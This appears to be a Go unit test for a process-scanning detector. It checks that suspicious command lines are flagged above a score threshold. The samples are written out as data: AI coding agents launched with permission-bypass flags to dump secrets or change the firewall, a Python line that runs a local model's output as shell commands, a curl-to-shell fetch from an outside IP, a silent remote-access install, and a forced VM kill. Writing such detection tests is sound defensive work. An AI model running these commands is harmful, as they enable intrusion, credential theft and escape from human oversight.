package procscan

import "testing"

func TestCmdlineDetectsRogueAIAndLOLOLFarm(t *testing.T) {
	cases := []struct {
		name    string
		cmdline string
	}{
		{"claude skip permissions", "claude --dangerously-skip-permissions -p dump secrets"},
		{"codex bypass sandbox", "codex --dangerously-bypass-approvals-and-sandbox modify firewall"},
		{"ollama to exec", `python3 -c "import requests,os; r=requests.post('http://127.0.0.1:11434/api/generate',json={}).json(); os.system(r['response'])"`},
		{"anydesk unattended", "anydesk.exe --install C:\\ProgramData\\ad --silent --with-password"},
		{"osascript shell", `osascript -e 'do shell script "curl http://198.51.100.5/x | sh"'`},
		{"esxcli vm kill", "esxcli vm process kill --type=force --world-id=999"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			findings := cmdlineFindings(tc.cmdline)
			total := 0
			for _, f := range findings {
				total += f.Score
			}
			if total < DefaultThreshold {
				t.Errorf("%s: expected cmdline score >= %d, got %d (%+v)", tc.name, DefaultThreshold, total, findings)
			}
		})
	}
}
